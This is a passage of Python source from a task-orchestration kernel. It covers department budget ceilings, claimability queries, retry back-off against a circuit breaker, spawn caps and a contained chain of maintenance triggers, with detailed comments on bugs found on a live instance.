                # A SWITCH (`unlimited`, `results_cap_blocks`) is not a ceiling and is replaced
                # outright. `bool` is a SUBCLASS of `int`, so `isinstance(v, bool)` has to be
                # checked explicitly or `min(True, False)` would decide the estate's switches.
                b[k] = v if isinstance(v, bool) or k not in b or isinstance(b[k], bool) \
                    else min(b[k], v)
        _float_keys = {"cost_per_run", "max_usd_per_dept_per_day", "reservation_usd_per_run"}
        return {k: (float(v) if k in _float_keys else int(v)) for k, v in b.items()}

    def budget_usage(self, dept_id: str) -> dict:
        """How much of a department's day is spent: what it STARTED, and what it PRODUCED.

        Two numbers, because they answer two different questions and the answer to one is not
        the answer to the other. Measured live 2026-11-12, last 24 hours:

            tools            8 started,  1 produced a result
            executive        8 started,  2 produced a result
            oss-growth       5 started,  0 produced a result
            career-pipeline  5 started,  5 produced a result
            freelance-agency 2 started,  2 produced a result

        `oss-growth` had 4 crashes and a timeout and produced NOTHING, and its seven scheduled
        operations could not start: the failures had spent the allowance the operations needed.
        The budget is of WORK, so it counts work delivered; the runaway bound is a separate
        ceiling over attempts (see `over_budget`).
        """
        since = (datetime.now(timezone.utc) - timedelta(days=1)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        # NO JOIN, and EVERY COUNT IS INSIDE THE WINDOW.
        #
        # Two mistakes were made here and the doctor caught both, which is the thing this whole
        # series is about. First: a LEFT JOIN on `outputs` MULTIPLIES the run rows, so every
        # count taken over them inflates with the number of outputs per run. Second, and worse:
        # the results count had no date filter at all, so it counted every result the department
        # had EVER produced -- it reported "22 of 12 results delivered" for a department that
        # had delivered 2 in the day. `EXISTS` asks the question per run and answers once, and
        # the window is stated on every count, so the number means what the name says.
        running, today, results = self.wconn.execute(
            "SELECT sum(r.status='running'), sum(r.started_at>?), "
            "sum(CASE WHEN r.started_at>? AND EXISTS (SELECT 1 FROM outputs o WHERE o.run_id=r.id) "
            "THEN 1 ELSE 0 END) "
            "FROM runs r JOIN tasks t ON t.id=r.task_id "
            "WHERE t.dept_id=?", (since, since, dept_id)).fetchone()
        return {"running": running or 0, "runs_last_24h": today or 0, "results_last_24h": results or 0}

    def _claimable_for(self, employee_id: str, stage: str | None, backed: set) -> bool:
        """Does this body have a READY task in its stage that is not backing off?

        The wake is asking the body to wake up. If the only thing waiting for it is a task
        whose runs keep failing, the body wakes, finds the same broken thing, and spends its
        lease again — which is what the backoff exists to prevent. The query mirrors the
        claim's own conditions (stage, not the kernel's script lane) so the wake and the claim
        agree on what is claimable.
        """
        # `stage` IS ONE STAGE, A STRING -- not a list of stages. Iterating it yielded its
        # CHARACTERS, so the query asked for stages IN ('r','e','s','e','a','r','c','h') and
        # found none: the guard meant to stop pointless wakes stopped EVERY wake, and the
        # instance dispatched nothing at all while every other guard read green.
        #
        # Measured live 2026-11-12, twice in one change: first the alias was missing
        # (`t.lane` with no `t`), and then this. Both failures were SILENT -- the dispatch
        # died, the schedule stayed live, the clock kept ticking, and the only evidence was a
        # line in a log nobody reads. That is the finding this audit is about.
        stages = [stage] if stage else [s for s in (self.org.employee(employee_id).get("stages") or ()) if s]
        if not stages:
            return False
        # The table is ALIASED, because the query names `t.lane` and an unaliased `FROM tasks`
        # has no `t`. Measured 2026-11-12: this shipped without the alias, so every wake
        # dispatch died with `OperationalError: no such column: t.lane` — 244 times in the
        # dispatch log, and the symptom the operator saw was NOTHING: the clock still ticked,
        # the schedule still read as live, and the only evidence was a line in a log nobody
        # reads. The instance was silently dead for an hour with every guard green.
        # AND THE CONDITIONS THAT MAKE IT CLAIMABLE *BY THIS BODY*, WHICH THE DOCSTRING ABOVE
        # PROMISED AND THE QUERY DID NOT APPLY. It asked only "is there a ready task in this stage
        # that is not backing off" -- no department, no assignee, no live parent -- so on an estate
        # with 958 ready tasks in one department it answered True for a body whose own department
        # held nothing it could reach. `narrowed` then read True, the breaker arm never fired, and
        # the refusal said "no claimable work" for a body the breaker was holding.
        #
        # MEASURED 2026-11-24: 21 of 47 stalled wakes had unassigned ready work in their OWN
        # department and stage, and every one was refused "no claimable work"; the one traced by
        # hand (a probation executor with a ready `improvement` execute stage in her own department)
        # held that stage in `backed_off()`, so the true sentence was the breaker's. A reader that
        # answers a DIFFERENT question than the writer records is this ledger's most frequent
        # defect, and here it also suppressed the sentence that would have named the cause.
        _who = self.org.employee(employee_id)
        _dept = (_who or {}).get("dept_id")
        # `emp:<id>` is the ref the claim's own query binds for `t.approver` and `t.assignee`;
        # the employee row carries no `ref` column, so reading one there yielded None.
        _ref = f"emp:{employee_id}"
        _classes = (_who or {}).get("task_classes") or []
        rows = self.wconn.execute(
            "SELECT t.id, t.task_class FROM tasks t WHERE t.status='ready' AND t.stage IN ("
            + ",".join("?" * len(stages)) + ") "
            "AND NOT (t.lane='script' AND t.stage='execute') "
            "AND EXISTS (SELECT 1 FROM tasks w WHERE w.id=t.parent_id "
            "            AND w.status NOT IN ('done','failed','cancelled')) "
            "AND (t.assignee IS NULL OR t.assignee=?) "
            "AND (t.dept_id=? OR t.dept_id IS NULL OR t.stage='verify') "
            "AND (t.stage<>'approve' OR t.approver=?) "
            # AND NO CLASS GATE WHEN THE BODY DECLARES NONE, because the claim's own query omits
            # the clause in that case; `IN ()` is a syntax error and an empty `task_classes` means
            # "any class" rather than "no class".
            + ("AND (t.task_class IS NULL OR t.task_class IN ("
               + ",".join("?" * len(_classes)) + "))" if _classes else ""),
            [*stages, _ref, _dept, _ref, *_classes] if _classes else
            [*stages, _ref, _dept, _ref]).fetchall()
        return any(r[0] not in backed for r in rows)

    def backed_off(self) -> list[str]:
        """Stages whose runs keep failing wait before the next try: 10 min after reaching the incident
        threshold, doubling with every further failure, at most a day. Retrying a broken harness at
        every wake fixes nothing; the incident does."""
        n0 = int(self.config["healing"]["run_failures_for_incident"])
        out = []
        # THE CLASS-AWARE BREAKER REPLACES THIS LADDER; THE LADDER IS THE FALLBACK FOR AN UNARMED
        # BREAKER. The objective this serves (clause 3) says the breaker replaces the class-blind
        # time ladder, and the two have been running side by side: the ladder computes a set and the
        # breaker computes a set, and `backed_off()` unions them.
        #
        # MEASURED LIVE 2026-11-23: the ladder returned 150 subjects and **all 150 were already in
        # the breaker's `gated_task_ids`** -- it contributed nothing a reader could not get from the
        # breaker, while carrying its own rule (10 min doubling to a day, same base for every class,
        # blind to what kind of subject it is holding). So the union was not belt-and-braces; it was
        # one mechanism's answer with a second, blinder mechanism's answer mixed in, and the refusal
        # text had to guess which produced a given id.
        #
        # The ladder is kept, not deleted, because `healing.breaker_enabled` defaults to FALSE: with
        # the breaker unarmed (`work.breaker is None`) this is the only back-off there is, and
        # dropping it would let every broken harness be retried at every wake. Which of the two is
        # consulted is now one decision rather than an accident of unioning.
        if self.work.breaker is not None:
            from holon.execution import breaker as _bk
            for t in _bk.gated_task_ids(self.wconn):
                if t not in out:
                    out.append(t)
            return out
        # The unit is the JOB, not the stage. A stage that runs and fails is retried as a NEW stage
        # (`_retry_or_fail`), so counting per stage put every failure in a bucket of one and the
        # back-off never engaged — and with `max_attempts` at 2 and the threshold at 3, the
        # INCIDENT never opened either. A command that fails every night ended its work `failed`
        # and told nobody. Grouped by the work and the stage: the same job, the same stage, failing.
        for r in self.wconn.execute(
                "SELECT max(r.task_id) AS task_id, count(*) AS n, max(r.ended_at) AS last FROM runs r "
                "JOIN tasks t ON t.id=r.task_id WHERE r.status='failed' AND t.status='ready' "
                "GROUP BY t.parent_id, t.stage HAVING n>=?", (n0,)).fetchall():
            wait = min(timedelta(minutes=10) * 2 ** (r["n"] - n0), timedelta(days=1))
            if r["last"] and datetime.strptime(r["last"], "%Y-%m-%dT%H:%M:%S.%fZ").replace(tzinfo=timezone.utc) \
                    + wait > datetime.now(timezone.utc):
                out.append(r["task_id"])
        # (The breaker's gated subjects are handled at the top now: when it is armed this whole
        # ladder is skipped, so there is nothing to union here.)
        return out

    def unlimited(self) -> bool:
        """`[budget] unlimited` (R3): every RUN and SPAWN ceiling is lifted, and the breaker stays.

        The ceilings are a runaway bound, and the breaker is what tells a runaway from a hard task.
        With this on, `over_budget()` and `script_spawn_cap()` report nothing -- but `backed_off()`
        and `smoke_blocked()` are untouched, so a gated subject is still excluded from the claim and
        a refusal still names the mode that stopped it.

        Default FALSE, and it stays false: the heartbeat imports the working tree, so a flag nobody
        tested must not start lifting ceilings on the next tick. Enabling it is a Chair act.
        """
        return self.config.get("budget", {}).get("unlimited") is True

    def script_spawn_cap(self) -> int:
        """How many script stages may be in flight at once (`[budget] script_spawn_cap`).

        0 means NO CAP -- the default, and what `unlimited` reports so the ceiling is lifted rather
        than set to a number that would still bind. A tested version of this feature once returned a
        real cap the tick never read; the guard that caught it asserts the tick consults this.
        """
        if self.unlimited():
            return 0
        # DEFAULT 8, NOT 0. `0` is the operator's explicit "unbounded", so a default of 0 would
        # mean an instance that declares nothing silently loses the bound -- the fail-open
        # direction this must not go. The default is a real number.
        default = 8
        cap = self.config.get("budget", {}).get("max_script_spawns_per_tick", default)
        try:
            return max(0, int(cap))
        except (TypeError, ValueError):
            # THE DEFAULT, NOT 0. `0` is the operator's explicit "unbounded", so a typo that
            # returned 0 silently LIFTED the bound -- the fail-open direction this method exists
            # to prevent. MEASURED 2026-11-25 (Hydrogen round 4): "eight" returned 0.
            return default

    def over_budget(self) -> list[str]:
        """Departments at a cap: their stages wait on the board until the department is under it again.

        THREE ceilings, each with its own meaning, because "how much work may this department
        do in a day" and "how many times may it try" are different questions:

          max_running_per_dept       -- bodies working at once. A cap BELOW the number of bodies
                                       is not a bound, it is an exclusion: while one body worked,
                                       the whole department was shut out, and the only symptom
                                       was the same line a department with no work prints.
          max_results_per_dept_per_day -- runs that PRODUCED A RESULT. The budget of work.
          max_runs_per_dept_per_day  -- runs STARTED. The runaway bound.

        A cap of n permits n: a department sitting exactly AT its allowance is not over it. The
        last run it was allowed is the one that takes it TO the cap, not past it.

        `max_results_per_dept_per_day` falls back to `max_runs_per_dept_per_day` when it is not
        set, so an instance that declares only the old key behaves exactly as it did.

        **`[budget] results_cap_blocks` (2026-11-16) separates the three by what they are FOR.**
        Concurrency and attempts are runaway bounds: a department past either is spending without
        delivering, and blocking it is the whole point. The results ceiling is a different animal --
        a department sitting AT it has SUCCEEDED, and blocking it there stops work that is going
        well. Measured on the live instance that motivated this: `executive` had delivered its 12
        of 12 and had **109 ready stages waiting**, and `community-loo` was at 40 of 12 with 52
        waiting -- two departments shut out of their own work by their own success. So the results
        ceiling can be made advisory without touching the other two: `results_cap_blocks = false`
        leaves the ceiling in place as a thing to REPORT and takes it out of this set. It defaults
        to `true`, which is exactly the behaviour every instance had before the key existed, so an
        instance that declares nothing changes nothing.
        """
        out = []
        for d in self.org.depts():
            cap = self.budget(d["slug"])
            attempts = cap.get("max_runs_per_dept_per_day") or 0
            results = cap.get("max_results_per_dept_per_day") or attempts
            # An ABSENT key means today's behaviour: the results ceiling blocks. A present key is
            # obeyed, so `false` is expressible -- the same rule the other 0-means-unset dials
            # follow, and for the same reason: the operator's setting is theirs.
            blocks = bool(cap.get("results_cap_blocks", True))
            caps_results = results if blocks else 0
            pol, allowance = self._cumulative_budget(d["slug"])
            if not (cap.get("max_running_per_dept") or attempts or caps_results or pol is not None):
                continue
            use = self.budget_usage(d["id"])
            if (cap.get("max_running_per_dept") and use["running"] >= cap["max_running_per_dept"]) or \
                    (caps_results and use["results_last_24h"] >= caps_results) or \
                    (attempts and use["runs_last_24h"] >= attempts):
                out.append(d["id"])
                continue
            if pol is not None:
                from holon.execution.budget import BudgetAdmissionError
                try:
                    self.budget_ledger.check_admission(f"dept:{d['slug']}", pol, incoming=allowance)
                except BudgetAdmissionError:
                    out.append(d["id"])
        # R3: with the ceilings lifted, no department is over a cap it no longer has. The breaker is
        # a separate mechanism and is deliberately NOT consulted here -- it gates subjects, not
        # departments, and folding the two together is what made the first version of this unsafe.
        return [] if self.unlimited() else out

    # ── telling the Chair: one message per heartbeat about what newly needs them ──

    @staticmethod
    def _cadence(cron: str | None) -> str:
        from holon.execution import digest
        return digest.cadence(cron, Kernel._per_day)

    def _approve_line(self, e) -> str:
        from holon.execution import digest
        return digest.approve_line(self, e, per_day_fn=Kernel._per_day)

    def _schedule_name(self, sid: str) -> str:
        from holon.execution import digest
        return digest.schedule_name(self, sid, per_day_fn=Kernel._per_day)

    def _incident_line(self, e) -> str:
        from holon.execution import digest
        return digest.incident_line(self.wconn, e)

    def pending_for_chair(self, since_seq: int) -> list[str]:
        from holon.execution import digest
        return digest.pending_for_chair(self, since_seq, per_day_fn=Kernel._per_day)

    def digest_rows(self, since_seq: int) -> list[dict]:
        from holon.execution import digest
        return digest.digest_rows(self, since_seq, per_day_fn=Kernel._per_day)

    def _pending_messages(self) -> list[str]:
        from holon.execution import digest
        return digest.pending_messages(self.wconn)

    def _setting(self, key: str) -> str | None:
        r = self.wconn.execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
        return r[0] if r else None

    def notify(self) -> dict | None:
        from holon.execution import digest
        return digest.notify(self, run_fn=subprocess.run)

    def _deliver(self) -> list[str]:
        from holon.execution import digest
        return digest.deliver(self, run_fn=subprocess.run)

    def _aged_approvals(self) -> list[dict]:
        from holon.execution import digest
        return digest.aged_approvals(self)

    def triggers(self, swept: list[dict] | None = None) -> list[dict]:
        """Every feedback loop, one at a time, each contained (2026-11-15).

        This was a bare chain of seventeen calls, and eight of them had no error handling of their own.
        A raise in any one skipped every actuator after it -- four of them ran AFTER `_doctor`, the
        backup among them -- and then skipped the schedule firing that follows this call in `tick()`.
        So a single wrong line in one check stopped the heartbeat entirely: no dispatch, no backup,
        no gc. Measured 2026-11-14, when exactly that happened and `holon-tick.service` began exiting
        1 every two minutes: the kernel was down and could not open an incident about itself, and its
        own summary line still read normal.

        Each loop is contained now. A failure is recorded in the return value -- so the tick's report
        says how many loops failed, not merely how many fired -- and an incident is opened for it,
        because a loop that stops running is the one failure no other sensor can see.
        """
        out: list[dict] = []
        failed: list[str] = []

        def run(name: str, fn) -> None:
            try:
                got = fn()
                if got:
                    out.extend(got)
            except Exception as e:                      # one loop must not stop the others
                failed.append(name)
                out.append({"trigger": name, "error": f"{type(e).__name__}: {e}"})
                try:
                    self._incident(f"Incident: the {name} loop failed",
                                   f"`{name}` raised {type(e).__name__}: {e}\n\nEvery loop after it in "
                                   f"`triggers()` still ran -- the chain is contained -- but this one did "
                                   f"nothing this tick. The traceback is in the journal for the "
                                   f"heartbeat unit.")
                except Exception as e2:                 # an incident path that fails is not worth dying for
                    out.append({"trigger": f"{name} (incident)", "error": f"{type(e2).__name__}: {e2}"})

        for name, fn in (("incidents", lambda: self._incidents(swept or [])),
                         ("failure incidents", self._resolve_failure_incidents),
                         ("recurring findings", self._recurring_findings),
                         ("rubric", self._lint_health),
                         ("build regression", self._build_regression),
                         ("guards", self._guard_triggers),
                         ("invariants", self._invariant_triggers),
                         ("probation reviews", self._probation_reviews),
                         ("department retros", self._department_retros),
                         ("evolution intake", self._evolution_intake),
                         ("doctor", self._doctor),
                         # AN AGED APPROVAL ASKS, rather than sitting `open` with no stage that
                         # says anything. Hooked AFTER `_doctor` so the chain keeps its order and
                         # this loop acts on the number `graph.approval_stale` already reports --
                         # one threshold, one reader that acts, so they cannot disagree.
                         ("aged approvals", self._aged_approvals),
                         ("backup", self._backup),
                         ("keys gc", self._keys_gc),
                         ("expiry", self._memory_expiry),
                         ("playbook refinements", self._playbook_refinements),
                         ("objective reviews", self._objective_reviews)):
            run(name, fn)
        self._trigger_failures = failed
        return out

